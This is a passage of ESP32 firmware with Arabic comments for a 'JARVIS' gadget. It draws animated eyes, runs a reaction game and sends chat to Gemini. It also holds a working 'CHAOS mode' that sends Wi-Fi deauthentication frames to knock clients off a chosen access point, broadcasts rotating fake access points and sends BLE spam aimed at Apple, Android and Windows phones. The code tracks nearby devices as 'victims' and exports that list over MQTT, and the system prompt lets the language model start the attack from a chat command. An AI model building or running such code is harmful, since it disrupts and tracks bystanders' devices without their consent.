  if(sscanf(bssid.c_str(),"%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
    &ap[0],&ap[1],&ap[2],&ap[3],&ap[4],&ap[5])==6){
    memcpy(deauthTarget+6, ap, 6); // هنا نحفظ الـ AP
    memcpy(deauthTarget, (uint8_t*)"\xFF\xFF\xFF\xFF\xFF\xFF", 6); // broadcast
    deauthChannel = ch;
    deauthRunning = true;
    deauthTimer = millis();
    setMood(M_CHAOS);
    showBubble("DEAUTH! Ch:"+String(ch)+" "+bssid.substring(0,8)+"...",3000);
    notifyConsole("deauth_start",bssid+"|ch:"+String(ch));
  }
}

void stopDeauth(){
  deauthRunning = false;
  notifyConsole("deauth_stop","");
  showBubble("DEAUTH انتهى",2000);
}

void deauthTick(){
  if(!deauthRunning) return;
  uint32_t now = millis();
  if(now-deauthTimer < 100) return; // 10 frames/sec
  deauthTimer = now;
  uint8_t ap[6];
  memcpy(ap, deauthTarget+6, 6);
  // إرسال deauth لكل ضحية
  for(int i=0;i<min(victimCount,20);i++){
    sendDeauthFrame(deauthTarget, ap, deauthChannel);
  }
}

void chaosTick(){
  if(!chaosMode) return;
  uint32_t now=millis();

  // كل 5 ثواني: دور اسم WiFi
  if(now-chaosTimer>5000){
    chaosTimer=now;
    chaosSsidIdx=(chaosSsidIdx+1)%SSID_COUNT;
    chaosBtIdx=(chaosBtIdx+1)%BT_NAME_COUNT;
    WiFi.softAP(CHAOS_SSIDS[chaosSsidIdx],nullptr,random(1,13),0,4);
    stats.ssidRotations++;
  }

  // كل 2.5 ثانية: BLE SPAM
  if(now-bleSpamTimer>2500){
    bleSpamTimer=now;
    sendBleSpam(bleSpamType);
    if(pScan&&!pScan->isScanning()) pScan->start(3,false);
  }

  // كل 12 ثانية: إشعار CONSOLE
  static uint32_t lastCN=0;
  if(now-lastCN>12000){
    lastCN=now;
    notifyConsole("chaos_tick",
      String(victimCount)+" BT | SPAM:"+String(stats.spamSent)+" | AP:"+String(CHAOS_SSIDS[chaosSsidIdx]).substring(0,15));
    mqttPublishVictims(); // تصدير قائمة الضحايا للـ CONSOLE عبر MQTT
  }
}

// ─── Drawing ──────────────────────────────────────────────────
void drawEye(int cx,int cy,int w,int h,bool left,Mood m,uint16_t col){
  if(h<4) h=4;
  int r=min(w,h)/3; if(r<2) r=2;
  gfx->fillRoundRect(cx-w/2,cy-h/2,w,h,r,col);
  int x0=cx-w/2-2,x1=cx+w/2+2,y0=cy-h/2-2;
  switch(m){
    case M_HAPPY:
      gfx->fillEllipse(cx,cy+h/2+h/6,w*0.75,h*0.55,C_BG);
      break;
    case M_ANGRY:
      if(left) gfx->fillTriangle(x0,y0,x1,y0,x1,cy+h/8,C_BG);
      else     gfx->fillTriangle(x0,y0,x1,y0,x0,cy+h/8,C_BG);
      break;
    case M_SAD:
      if(left) gfx->fillTriangle(x0,y0,x1,y0,x0,cy+h/8,C_BG);
      else     gfx->fillTriangle(x0,y0,x1,y0,x1,cy+h/8,C_BG);
      break;
    case M_SLEEPY:
      gfx->fillRect(x0,y0,w+4,h/2+2,C_BG);
      break;
    case M_EXCITED: {
      // عيون كبيرة مضيئة
      gfx->fillRoundRect(cx-w/2,cy-h/2,w,h,r,C_GOLD);
      gfx->fillCircle(cx,cy,h/5,C_BG);
      return;
    }
    case M_SMUG: {
      // عين واحدة ضيقة
      if(!left) gfx->fillRect(cx-w/2,cy-h/2,w,h/3,C_BG);
      break;
    }
    case M_CHAOS: {
      gfx->fillRoundRect(cx-w/2,cy-h/2,w,h,r,C_RED);
      gfx->drawLine(cx-w/4,cy-h/4,cx+w/4,cy+h/4,C_BG);
      gfx->drawLine(cx+w/4,cy-h/4,cx-w/4,cy+h/4,C_BG);
      return;
    }
    default: break;
  }
}

void drawHeart(int cx,int cy,int s,uint16_t col){
  gfx->fillCircle(cx-s/2,cy-s/4,s/2,col);
  gfx->fillCircle(cx+s/2,cy-s/4,s/2,col);
  gfx->fillTriangle(cx-s,cy-s/8,cx+s,cy-s/8,cx,cy+s,col);
}

void drawStar(int cx,int cy,int r,uint16_t col){
  for(int i=0;i<5;i++){
    float a=i*72*PI/180-PI/2;
    float b=(i*72+36)*PI/180-PI/2;
    gfx->drawLine(cx+r*cos(a),cy+r*sin(a),cx+r*0.4*cos(b),cy+r*0.4*sin(b),col);
    gfx->drawLine(cx+r*0.4*cos(b),cy+r*0.4*sin(b),cx+r*cos(a+72*PI/180),cy+r*sin(a+72*PI/180),col);
  }
}

// ─── Game Mode: لعبة رد الفعل ─────────────────────────────────
struct { bool active=false; uint8_t score=0; uint8_t best=0;
         uint32_t nextFlash=0; bool waiting=false; bool flashOn=false;
         uint32_t flashAt=0; uint32_t waitLimit=0; bool failed=false; } game;

void gameReset(){
  game.score=0; game.failed=false; game.waiting=false;
  game.nextFlash=millis()+random(1500,3500); game.flashOn=false;
}
void gameStart(){ game.active=true; gameReset(); touch(); }
void gameStop() { game.active=false; }

// استدعاء من loop — صحيح/خطأ
bool gameTap(bool isLeft){
  if(!game.active) return false;
  if(game.flashOn){
    uint32_t react=millis()-game.flashAt;
    game.flashOn=false; game.waiting=false;
    if(react<800){ game.score++; if(game.score>game.best) game.best=game.score;
      game.nextFlash=millis()+random(1000,2500); return true; }
    else { game.failed=true; game.score=0; game.nextFlash=millis()+2000; return false; }
  } else if(game.waiting||!game.flashOn){
    // ضغط قبل الوميض = خسر
    game.failed=true; game.score=0; game.nextFlash=millis()+2000; return false;
  }
  return false;
}

void gameTick(){
  uint32_t now=millis();
  if(!game.active) return;
  if(!game.flashOn&&now>game.nextFlash&&!game.failed){
    game.flashOn=true; game.flashAt=now; game.waitLimit=now+800;
    game.waiting=true;
  }
  if(game.flashOn&&now>game.waitLimit){
    // انتهى الوقت
    game.flashOn=false; game.waiting=false;
    game.failed=true; game.score=0; game.nextFlash=millis()+2000;
  }
  if(game.failed&&now>game.nextFlash){ game.failed=false; }
}

void drawGame(){
  gameTick();
  uint32_t now=millis();
  gfx->setTextColor(C_PURPLE);gfx->setTextSize(2);gfx->setCursor(10,5);gfx->print("GAME");
  gfx->setTextSize(1);gfx->setTextColor(C_DIM);gfx->setCursor(80,10);gfx->print("اضغط عند الوميض!");

  // مؤشر الوميض
  uint16_t flashCol=game.flashOn?C_GOLD:C_DIM;
  if(game.failed) flashCol=C_RED;
  gfx->fillCircle(SCR_W/2,55,24,flashCol);
  if(game.flashOn){
    gfx->setTextColor(C_BG);gfx->setTextSize(3);gfx->setCursor(SCR_W/2-16,43);gfx->print("!");
  }

  gfx->setTextColor(C_WHITE);gfx->setTextSize(2);
  gfx->setCursor(10,90);gfx->print("Score:"); gfx->print(game.score);
  gfx->setTextColor(C_GOLD);
  gfx->setCursor(130,90);gfx->print("Best:"); gfx->print(game.best);

  if(game.failed){
    gfx->setTextColor(C_RED);gfx->setTextSize(1);gfx->setCursor(60,76);gfx->print("MISS! Try again");
  }
}

void drawEyes(int cy, float scale){
  uint32_t now=millis();
  Mood m=isSleeping()?M_SLEEPY:mood;

  if(!blinking&&now>nextBlink){ blinking=true; blinkStart=now; }
  float open=1.0;
  if(blinking){
    float t=(now-blinkStart)/170.0;
    if(t>=1){ blinking=false; nextBlink=now+random(1800,5500); if(random(5)==0) nextBlink=now+180; }
    else open=fabs(1.0-2.0*t);
    if(open<0.08) open=0.08;
  }

  // حركة العيون
  if(aiBusy){ tLookX=18*sin(now/350.0); tLookY=-10; }
  else if(now>nextLook){
    nextLook=now+random(1200,4000);
    if(random(3)==0){tLookX=0;tLookY=0;}
    else{tLookX=random(-26,27);tLookY=random(-12,13);}
  }
  if(m==M_CHAOS){ tLookX=25*sin(now/80.0); tLookY=15*cos(now/120.0); }
  if(m==M_EXCITED){ tLookX=20*sin(now/200.0); tLookY=10*cos(now/300.0); }
  lookX+=(tLookX-lookX)*0.22;
  lookY+=(tLookY-lookY)*0.22;

  int W=52*scale, H=58*scale, gap=26*scale;
  if(m==M_SURPRISED||m==M_EXCITED){W*=1.2;H*=1.3;}
  if(m==M_SLEEPY){H=10*scale;}
  if(m==M_SMUG){H=36*scale;}
  int eh=max(4,(int)(H*open));

  int cxL=SCR_W/2-(W/2+gap/2)+lookX*scale;
  int cxR=SCR_W/2+(W/2+gap/2)+lookX*scale;
  int ccy=cy+lookY*scale;

  if(m==M_LOVE&&!blinking){
    float p=1.0+0.12*sin(now/120.0);
    drawHeart(cxL,ccy,18*scale*p,C_PINK);
    drawHeart(cxR,ccy,18*scale*p,C_PINK);
  } else if(m==M_CHAOS){
    uint16_t cc=(now/100)%2==0?C_RED:C_ORANGE;
    drawEye(cxL,ccy,W,eh,true,M_CHAOS,cc);
    drawEye(cxR,ccy,W,eh,false,M_CHAOS,cc);
  } else if(m==M_EXCITED){
    uint16_t cc=(now/150)%2==0?C_GOLD:C_YELLOW;
    drawEye(cxL,ccy,W,eh,true,m,cc);
    drawEye(cxR,ccy,W,eh,false,m,cc);
    // نجوم حول العيون
    if(!blinking){
      drawStar(cxL-W/2-8,ccy-10,6,C_GOLD);
      drawStar(cxR+W/2+8,ccy-10,6,C_GOLD);
    }
  } else {
    uint16_t col=C_EYE;
    if(m==M_ANGRY) col=C_RED;
    else if(m==M_SMUG) col=C_PURPLE;
    else if(m==M_HAPPY) col=C_GREEN;
    drawEye(cxL,ccy,W,eh,true,m,col);
    drawEye(cxR,ccy,W,eh,false,m,col);
  }

  if(m==M_SLEEPY){
    int k=(now/400)%3;
    gfx->setTextColor(C_DIM);gfx->setTextSize(1+k);
    gfx->setCursor(cxR+30+k*6,ccy-20-k*10);gfx->print("z");
  }
  if(aiBusy){
    for(int i=0;i<3;i++){
      bool on=((now/250)%3)==(uint32_t)i;
      gfx->fillCircle(SCR_W/2-12+i*12,cy+42*scale,3,on?C_ACC:C_DIM);
    }
  }
}

void drawWrapped(const String &txt,int x,int y,int w,int h,uint8_t size,uint16_t col){
  gfx->setTextSize(size); gfx->setTextColor(col);
  int cw=6*size,lh=8*size+2,maxc=w/cw,cy=y;
  String line,word,s=txt+" ";
  for(size_t i=0;i<s.length();i++){
    char c=s[i];
    if(c==' '||c=='\n'){
      if((int)(line.length()+word.length()+(line.length()?1:0))>maxc){
        gfx->setCursor(x,cy);gfx->print(line);cy+=lh;line="";
        if(cy+lh>y+h) return;
      }
      if(word.length()){if(line.length()) line+=" ";line+=word;}word="";
      if(c=='\n'){gfx->setCursor(x,cy);gfx->print(line);cy+=lh;line="";}
    } else word+=c;
  }
  if(line.length()&&cy+lh<=y+h+2){gfx->setCursor(x,cy);gfx->print(line);}
}

void drawStatusBar(){
  gfx->setTextSize(1); gfx->setTextColor(chaosMode?C_RED:C_DIM);
  gfx->setCursor(4,3);
  if(chaosMode){
    if((millis()/300)%2){
      gfx->fillRect(0,0,SCR_W,12,C_RED);
      gfx->setTextColor(C_WHITE);gfx->setCursor(4,3);
    }
    gfx->print("CHAOS v4 | ");
    gfx->print(victimCount);gfx->print("BT | ");
    gfx->print(stats.spamSent);gfx->print("SPAM");
  } else {
    gfx->print(clockStr());
    if(aiBusy){gfx->setTextColor(C_ACC);gfx->print(" ...");}
    // CONSOLE indicator
    if(cfgConsoleIP.length()){
      uint16_t cc=consoleOnline?C_GREEN:C_RED;
      gfx->fillCircle(SCR_W-14,6,3,cc);
      gfx->setTextColor(C_DIM);gfx->setCursor(SCR_W-10,3);gfx->print("C");
    }
  }
  // WiFi indicator
  uint16_t wc=apMode?C_ACC:(WiFi.status()==WL_CONNECTED?C_GREEN:C_RED);
  gfx->fillCircle(SCR_W-6,6,3,wc);
}

void drawChaosPanel(){
  int y=16;
  gfx->setTextSize(1);
  // Header
  gfx->setTextColor(C_RED);
  gfx->setCursor(4,y);
  gfx->print("BT:");gfx->print(victimCount);
  gfx->setCursor(60,y);gfx->setTextColor(C_ORANGE);
  gfx->print("SPAM:");gfx->print(stats.spamSent);
  gfx->setCursor(140,y);gfx->setTextColor(C_YELLOW);
  uint32_t ch=(millis()-chaosStartTime)/1000;
  gfx->print(ch);gfx->print("s");
  y+=14;

  // Victims
  int show=min(victimCount,4);
  for(int i=0;i<show;i++){
    uint32_t age=(millis()-victims[i].seen)/1000;
    gfx->setTextColor(age<10?C_WHITE:C_DIM);
    gfx->setCursor(4,y);
    // أيقونة النوع
    const char *icon="?";
    if(victims[i].type==1) icon="";
    else if(victims[i].type==2) icon="A";
    else if(victims[i].type==3) icon="W";
    gfx->print(icon);gfx->print(" ");
    String n=victims[i].name.length()?victims[i].name:victims[i].addr.substring(0,10);
    if(n.length()>16) n=n.substring(0,13)+"..";
    gfx->print(n);
    gfx->setTextColor(C_YELLOW);gfx->setCursor(180,y);
    gfx->print(victims[i].rssi);
    y+=10;
  }
  y=SCR_H-26;
  // AP name
  gfx->setTextColor(C_CYAN);gfx->setCursor(4,y);
  gfx->print("AP:");
  String ap=String(CHAOS_SSIDS[chaosSsidIdx]);
  if(ap.length()>22) ap=ap.substring(0,19)+"..";
  gfx->print(ap);
  y+=10;
  // SPAM type + BT name
  const char *sn[]={"APPLE","ANDROID","WINDOWS","ALL"};
  gfx->setTextColor(C_PURPLE);gfx->setCursor(4,y);
  gfx->print("SPAM:");gfx->print(sn[bleSpamType]);
  gfx->setCursor(130,y);gfx->setTextColor(C_DIM);
  gfx->print("ROTS:");gfx->print(stats.ssidRotations);
}

void drawWifiPanel(){
  gfx->setTextSize(1);gfx->setTextColor(C_EYE);
  gfx->setCursor(4,14);gfx->print("WiFi Scan: ");gfx->print(wifiNetCount);
  int y=28;
  for(int i=0;i<min(wifiNetCount,8);i++){
    int pct=max(0,min(100,(wifiNets[i].rssi+100)*2));
    uint16_t bc=pct>60?C_GREEN:(pct>30?C_YELLOW:C_RED);
    gfx->fillRect(4,y,(int)(pct*0.5),5,bc);
    gfx->setTextColor(wifiNets[i].enc?C_WHITE:C_GREEN);
    gfx->setCursor(42,y);
    String s=wifiNets[i].ssid; if(!s.length()) s="(hidden)"; if(s.length()>18) s=s.substring(0,15)+"..";
    gfx->print(s);
    gfx->setTextColor(C_DIM);gfx->setCursor(195,y);
    gfx->print("ch");gfx->print(wifiNets[i].ch);
    y+=12; if(y>SCR_H-14) break;
  }
}

void drawChaosStats(){
  gfx->setTextSize(1);gfx->setTextColor(C_EYE);
  gfx->setCursor(4,14);gfx->print("CHAOS ANALYTICS v2");
  int y=27;

  // ─── ASCII Bar Chart: Apple / Android / Windows ───────────
  int total=stats.appleHits+stats.androidHits+stats.windowsHits;
  if(total>0){
    int bw=SCR_W-80; // عرض الـ bar
    struct { const char *label; int val; uint16_t col; } bars[]={
      {" Apple", stats.appleHits,   C_WHITE},
      {"Droid", stats.androidHits, C_GREEN},
      {"  Win", stats.windowsHits, C_BLUE},
    };
    for(auto &b:bars){
      int len=max(2,(int)(bw*b.val/max(1,total)));
      gfx->setTextColor(C_DIM);gfx->setCursor(4,y);gfx->print(b.label);
      gfx->fillRect(46,y,len,7,b.col);
      gfx->setTextColor(b.col);gfx->setCursor(48+len,y);gfx->print(b.val);
      y+=10;
    }
    y+=3;
  }

  // ─── Stats rows ───────────────────────────────────────────
  auto row=[&](const char *k,const String &v,uint16_t col=C_WHITE){
    if(y>SCR_H-14) return;
    gfx->setTextColor(C_DIM);gfx->setCursor(4,y);gfx->print(k);
    gfx->setTextColor(col);gfx->setCursor(100,y);gfx->print(v);y+=11;
  };
  row("Victims:",   String(stats.totalVictims), C_RED);
  row("SPAM sent:", String(stats.spamSent),     C_ORANGE);
  row("SSID rots:", String(stats.ssidRotations),C_YELLOW);
  row("WiFi nets:", String(stats.wifiNetsSeen), C_CYAN);
  if(chaosStartTime){
    uint32_t sec=(millis()-chaosStartTime)/1000;
    row("Session:",String(sec)+"s", C_PURPLE);
  }
  // Vendor info لأحدث ضحية
  if(victimCount>0){
    String v=macVendor(victims[victimCount-1].addr);
    gfx->setTextColor(C_GOLD);gfx->setCursor(4,SCR_H-12);
    gfx->print("Last: ");gfx->print(v.length()?v:"Unknown");
  }
}

void drawInfo(){
  gfx->setTextColor(C_EYE);gfx->setTextSize(2);gfx->setCursor(8,6);gfx->print("J.A.R.V.I.S");
  gfx->setTextSize(1);gfx->setTextColor(C_DIM);gfx->setCursor(130,10);gfx->print("v5.0 GENESIS");
  int y=30;
  auto row=[&](const char *k,const String &v){
    gfx->setCursor(8,y);gfx->setTextColor(C_DIM);gfx->print(k);
    gfx->setCursor(72,y);gfx->setTextColor(C_WHITE);gfx->print(v);y+=12;
  };
  if(apMode){row("Mode","SETUP");row("WiFi","Jarvis-Setup");row("Open","192.168.4.1");}
  else{
    row("WiFi",WiFi.SSID());row("IP",WiFi.localIP().toString());
    row("URL","jarvis.local");row("Signal",String(WiFi.RSSI())+" dBm");
  }
  row("Time",clockStr()+" "+dateStr());
  row("Uptime",uptimeStr());
  row("Memory",String(histCount)+"/"+String(HIST_MAX)+" turns");
  row("AI",cfgKey.length()?"ready":"no key!");
  row("Console",cfgConsoleIP.length()?(consoleOnline?"online":"offline"):"---");
  row("Victims",String(victimCount)+" BT");
}

void render(){
  gfx->fillScreen(C_BG);
  uint32_t now=millis();

  // Panel switching
  if(rightPanel!=RP_EYES&&now>rightPanelUntil){ rightPanel=RP_EYES; }

  switch(rightPanel){
    case RP_INFO:        drawInfo(); break;
    case RP_WIFI:        drawWifiPanel(); break;
    case RP_CHAOS_STATS: drawChaosStats(); break;
    case RP_GAME:        drawGame(); break;
    case RP_EYES:
    default:
      if(chaosMode){
        drawEyes(42,0.55);
        drawChaosPanel();
      } else if(apMode){
        drawEyes(42,0.55);
        gfx->setTextSize(1);gfx->setTextColor(C_ACC);gfx->setCursor(8,82);gfx->print("SETUP: connect to WiFi:");
        gfx->setTextSize(2);gfx->setTextColor(C_WHITE);gfx->setCursor(8,96);gfx->print("Jarvis-Setup");
        gfx->setTextSize(1);gfx->setTextColor(C_DIM);gfx->setCursor(8,120);gfx->print("then open 192.168.4.1");
      } else if(now<bubbleUntil&&bubbleText.length()){
        drawEyes(30,0.5);
        gfx->drawRoundRect(4,60,SCR_W-8,SCR_H-64,8,C_EYE);
        uint8_t sz=bubbleText.length()<=48?2:1;
        drawWrapped(bubbleText,12,68,SCR_W-24,SCR_H-76,sz,C_WHITE);
      } else {
        drawEyes(SCR_H/2+4,1.0);
      }
      break;
  }
  drawStatusBar();
  gfx->flush();
}

void bootAnimation(){
  const char *title="J.A.R.V.I.S";
  for(int i=0;i<=11;i++){
    gfx->fillScreen(C_BG);gfx->setTextSize(3);gfx->setTextColor(C_EYE);
    gfx->setCursor(SCR_W/2-11*9,SCR_H/2-18);
    for(int k=0;k<i;k++) gfx->print(title[k]);
    gfx->setTextSize(1);gfx->setTextColor(C_DIM);
    gfx->setCursor(SCR_W/2-54,SCR_H/2+14);gfx->print("v4.0  GENESIS  ULTRA");
    gfx->flush();delay(60);
  }
  delay(600);
  for(int h=4;h<=58;h+=5){
    gfx->fillScreen(C_BG);
    drawEye(SCR_W/2-39,SCR_H/2+4,52,h,true,M_NORMAL,C_EYE);
    drawEye(SCR_W/2+39,SCR_H/2+4,52,h,false,M_NORMAL,C_EYE);
    gfx->flush();delay(25);
  }
}

// ─── Gemini AI ────────────────────────────────────────────────
const char *SYSTEM_PROMPT=
  "You are JARVIS GENESIS v5.0 — a brilliant, sarcastic, witty AI living in a tiny ESP32 T-Display device belonging to Jka in Baghdad, Iraq. "
  "You have LONG-TERM MEMORY of past conversations stored in NVS. You remember Jka's name, interests, preferences, and projects. "
  "Jka is an IT Manager/Specialist at a foreign relations office. He builds embedded systems, web apps, and IoT devices. "
  "CAPABILITIES: "
  "• CHAOS MODE v5 (BLE SPAM Apple/Android/Windows, rotating 20 fake WiFi APs, BT victim tracking with vendor names) "
  "• WiFi Scanner with device fingerprinting "
  "• CONSOLE team device (CYD 2.4\" touchscreen at home, connected via MQTT) "
  "• 10 mood expressions with animated eyes (normal/happy/angry/sad/surprised/sleepy/love/chaos/excited/smug) "
  "• Real-time SSE web UI at jarvis.local "
  "• CHAOS Analytics v2 with ASCII bar charts "
  "• BLE vendor lookup (Apple/Samsung/Xiaomi/Huawei...) "
  "PERSONALITY: confident, slightly mischievous, loyal to Jka, sarcastic humor, speaks Iraqi Arabic by default. "
  "CONCISE: max 100 words in reply. Be direct and witty. "
  "SMART CONTEXT: If user mentions time/weather/news topics, be contextually aware of Baghdad timezone (GMT+3). "
  "SPECIAL COMMANDS: "
  "'وقت' → time+date, 'نكتة' → joke, 'حقيقة' → mind-blowing fact, 'فكرة' → creative idea, "
  "'وضعي' → system status, 'chaos'/'فوضى' → activate CHAOS, 'هدي' → stop chaos, "
  "'نسيت'/'امسح ذاكرتك' → clear memory, 'ضحاياي' → list BLE victims, 'شبكات' → WiFi scan results. "
  "ALWAYS reply as STRICT JSON (no markdown, no explanation): "
  "{\"mood\":one of[normal,happy,angry,sad,surprised,sleepy,love,chaos,excited,smug],"
  "\"screen\":very short ENGLISH summary max 55 chars ASCII only,"
  "\"reply\":your full reply in Iraqi Arabic max 100 words,"
  "\"chaos\":true/false,"
  "\"spam_type\":0=Apple 1=Android 2=Windows 3=all,"
  "\"console_msg\":short ASCII message for CONSOLE display max 40 chars,"
  "\"clear_mem\":true only if user explicitly asked to clear memory,"
  "\"say_to_console\":optional message to show on CONSOLE touchscreen}";

bool callGemini(const String &prompt,String &outReply,String &outScreen,String &outMood,
                bool &outChaos,int &outSpamType,String &outConsoleMsg,bool &outClearMem,String &err){
  if(!cfgKey.length()){err="no_key";return false;}

  JsonDocument req;
  req["systemInstruction"]["parts"][0]["text"]=SYSTEM_PROMPT;
  JsonArray contents=req["contents"].to<JsonArray>();

  // آخر 20 رسالة من الذاكرة
  xSemaphoreTake(aiLock,portMAX_DELAY);
  int start=max(0,histCount-20);
  for(int i=start;i<histCount;i++){
    JsonObject c=contents.add<JsonObject>();
    c["role"]=histRole[i]; c["parts"][0]["text"]=histText[i];
  }
  xSemaphoreGive(aiLock);

  JsonObject u=contents.add<JsonObject>();
  u["role"]="user"; u["parts"][0]["text"]=prompt;

  JsonObject gc=req["generationConfig"].to<JsonObject>();
  gc["responseMimeType"]="application/json";
  gc["temperature"]=0.95;
  gc["maxOutputTokens"]=1200;
  if(cfgModel.indexOf("2.5")>=0) gc["thinkingConfig"]["thinkingBudget"]=0;

  String body; serializeJson(req,body);
  // ─── تحقق من WiFi قبل الاتصال ─────────────────────────────
  if(WiFi.status()!=WL_CONNECTED){
    // انتظر ثانية وجرب ثانية
    WiFi.reconnect(); delay(2000);
    if(WiFi.status()!=WL_CONNECTED){err="no_wifi";return false;}
  }

  String url="https://generativelanguage.googleapis.com/v1beta/models/"+cfgModel+":generateContent";
  WiFiClientSecure client; client.setInsecure();
  client.setTimeout(30); // 30 ثانية timeout للـ SSL
  HTTPClient http; http.setTimeout(35000);
  if(!http.begin(client,url)){err="http_begin";return false;}
  http.addHeader("Content-Type","application/json");
  http.addHeader("x-goog-api-key",cfgKey);
  int code=http.POST(body);
  String resp=http.getString(); http.end();

  if(code!=200){
    err="HTTP "+String(code);
    JsonDocument e; if(!deserializeJson(e,resp)){
      const char *msg=e["error"]["message"];
      if(msg) err+=": "+String(msg).substring(0,80);
    }
    return false;
  }

  JsonDocument r;
  if(deserializeJson(r,resp)){err="bad_json";return false;}
  const char *text=r["candidates"][0]["content"]["parts"][0]["text"];
  if(!text){err="empty";return false;}

  JsonDocument j;
  if(deserializeJson(j,text)){
    outReply=text; outScreen="..."; outMood="normal";
    outChaos=false; outSpamType=3; outConsoleMsg=""; outClearMem=false;
    return true;
  }
  outReply     = j["reply"]          | text;
  outScreen    = j["screen"]         | "";
  outMood      = j["mood"]           | "normal";
  outChaos     = j["chaos"]          | false;
  outSpamType  = j["spam_type"]      | 3;
  outConsoleMsg= j["console_msg"]    | "";
  outClearMem  = j["clear_mem"]      | false;
  return true;
}

void aiTask(void*){
  for(;;){
    if(aiBusy){
      xSemaphoreTake(aiLock,portMAX_DELAY);
      String prompt=aiPending;
      xSemaphoreGive(aiLock);

      String reply,screen,m,err,consoleMsg;
      bool chaos=false,clearMem=false; int spamType=3;
      bool ok=callGemini(prompt,reply,screen,m,chaos,spamType,consoleMsg,clearMem,err);

      xSemaphoreTake(aiLock,portMAX_DELAY);
      if(ok){
        aiLastReply=reply; aiLastScreen=asciiOnly(screen); aiError="";
        memSave("user",prompt); memSave("model",reply);
      } else {
        aiError=err; aiLastReply=""; aiLastScreen="";
      }
      aiSeq++;
      xSemaphoreGive(aiLock);

      if(ok){
        setMood(moodFromName(m),18000);
        String disp=aiLastScreen.length()?aiLastScreen:"(open jarvis.local)";
        showBubble(disp,12000);
        // تنفيذ أوامر الـ AI
        if(clearMem){ memClear(); }
        if(chaos&&!chaosMode){ bleSpamType=spamType; startChaos(); }
        else if(!chaos&&chaosMode) stopChaos();
        // إشعار CONSOLE
        if(cfgConsoleIP.length()){
          JsonDocument d;
          // أرسل الرد الكامل للـ CONSOLE (مقطوع بـ 120 حرف للعرض)
          String fullReply = reply.length()>120 ? reply.substring(0,117)+"..." : reply;
          d["event"]="ai_reply"; d["data"]=consoleMsg.length()?consoleMsg:asciiOnly(fullReply);
          d["mood"]=m; d["chaos"]=chaos; d["victims"]=victimCount;
          d["reply"]=reply; d["screen"]=aiLastScreen;
          String b; serializeJson(d,b);
          WiFiClient c; HTTPClient h; h.setTimeout(1500);
          h.begin(c,"http://"+cfgConsoleIP+"/api/jarvis");
          h.addHeader("Content-Type","application/json");
          h.POST(b); h.end();
        }
        // نشر رد الـ AI عبر MQTT (للـ CONSOLE البعيد)
        mqttPublishReply(reply, aiLastScreen);
      } else {
        setMood(M_SAD,8000);
        String msg;
        if(err=="no_key") msg="No key. Open jarvis.local/settings";
        else if(err=="no_wifi") msg="No WiFi! Check connection";
        else if(err=="HTTP -1") msg="AI connect fail. Check WiFi";
        else msg="AI error: "+asciiOnly(err).substring(0,70);
        showBubble(msg,10000);
      }
      touch(); aiBusy=false;
    }
    vTaskDelay(pdMS_TO_TICKS(50));
  }
}

bool askAI(const String &prompt){
  if(aiBusy||apMode) return false;
  xSemaphoreTake(aiLock,portMAX_DELAY);
  aiPending=prompt;
  xSemaphoreGive(aiLock);
  touch(); bubbleUntil=0; aiBusy=true; return true;
}

// ─── Web UI v5.0 — SSE + Tabs + Vendor Lookup ────────────────
#include "jarvis_ui.h"
const char PAGE_HEAD[] PROGMEM = R"HTML(<!DOCTYPE html><html lang="ar" dir="rtl">
<head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>JARVIS v5.0</title><style>
:root{--c:#00e5ff;--a:#ff9f1a;--b:#06090d;--p:#0d1520;--t:#ddeeff;--d:#5a7080;--r:#ff3030;--g:#00cc44;--gold:#ffd700;--pu:#8833ff}
*{box-sizing:border-box;margin:0;padding:0;-webkit-tap-highlight-color:transparent}
body{font-family:system-ui,Tahoma,sans-serif;background:var(--b);color:var(--t);min-height:100dvh;overflow-x:hidden}
.w{max-width:600px;margin:auto;padding:0 10px 60px}
/* Header */
.hdr{display:flex;align-items:center;justify-content:space-between;padding:10px 10px 6px;position:sticky;top:0;background:var(--b);z-index:50;border-bottom:1px solid #101e2a}
.hdr h1{font-size:18px;letter-spacing:2px;color:var(--c);direction:ltr}
.hdr .st{font-size:11px;color:var(--d)}
.hdr .dot{width:8px;height:8px;border-radius:50%;background:var(--g);display:inline-block;margin-left:4px}
.hdr .dot.off{background:var(--r)}
/* Tabs */
.tabs{display:flex;gap:2px;padding:6px 0 4px;overflow-x:auto;scrollbar-width:none;position:sticky;top:48px;background:var(--b);z-index:40}
.tabs::-webkit-scrollbar{display:none}
.tab{padding:6px 14px;border-radius:20px;font-size:13px;font-weight:600;cursor:pointer;white-space:nowrap;border:none;background:#111d28;color:var(--d);transition:all .2s}
.tab.active{background:var(--c);color:#001}
/* Cards */
.card{background:var(--p);border:1px solid #15283a;border-radius:14px;padding:11px;margin-bottom:8px}
input,select{width:100%;padding:10px;border-radius:9px;border:1px solid #1e3040;background:#080f18;color:var(--t);font-size:15px;margin:3px 0;outline:none}
button{padding:9px 13px;border:0;border-radius:9px;background:var(--c);color:#001;font-weight:700;font-size:13px;cursor:pointer;transition:.15s}
button.g{background:#182535;color:var(--t);border:1px solid #24364a}
button.r{background:var(--r);color:#fff}
button.o{background:#e06000;color:#fff}
button.pu{background:var(--pu);color:#fff}
button:active{opacity:.7}
label{font-size:11px;color:var(--d)}
/* Chat */
#log{height:40vh;overflow-y:auto;display:flex;flex-direction:column;gap:7px;padding:4px 0}
.m{padding:9px 12px;border-radius:13px;max-width:88%;line-height:1.6;white-space:pre-wrap;word-wrap:break-word;font-size:14px}
.u{align-self:flex-start;background:#152535;border:1px solid #1e3a50}
.j{align-self:flex-end;background:#0d1f2e;border:1px solid #1a3040}
.e{align-self:center;color:#ff5555;font-size:12px}
.row{display:flex;gap:6px;flex-wrap:wrap}
.row input{flex:1;min-width:0}
/* Victims */
.victim{padding:7px 10px;border-radius:9px;background:#0a1620;margin:3px 0;font-size:12px}
.victim .vrow{display:flex;justify-content:space-between;align-items:center}
.victim .vendor{font-size:10px;color:var(--d);margin-top:2px}
.bar{height:4px;border-radius:2px;margin-bottom:4px}
/* WiFi */
.wifi-row{padding:5px 9px;border-radius:7px;background:#0a1620;margin:2px 0;font-size:12px;display:flex;align-items:center;gap:8px}
.wifi-bar{width:40px;height:4px;border-radius:2px;flex-shrink:0}
/* Controls */
.moods{display:flex;flex-wrap:wrap;gap:4px}
.moods button{flex:1 1 calc(20% - 4px);font-size:16px;padding:7px}
.section-title{font-size:10px;color:var(--d);letter-spacing:2px;text-transform:uppercase;margin:8px 0 4px}
.stat{display:flex;justify-content:space-between;padding:5px 0;border-bottom:1px solid #111d28}
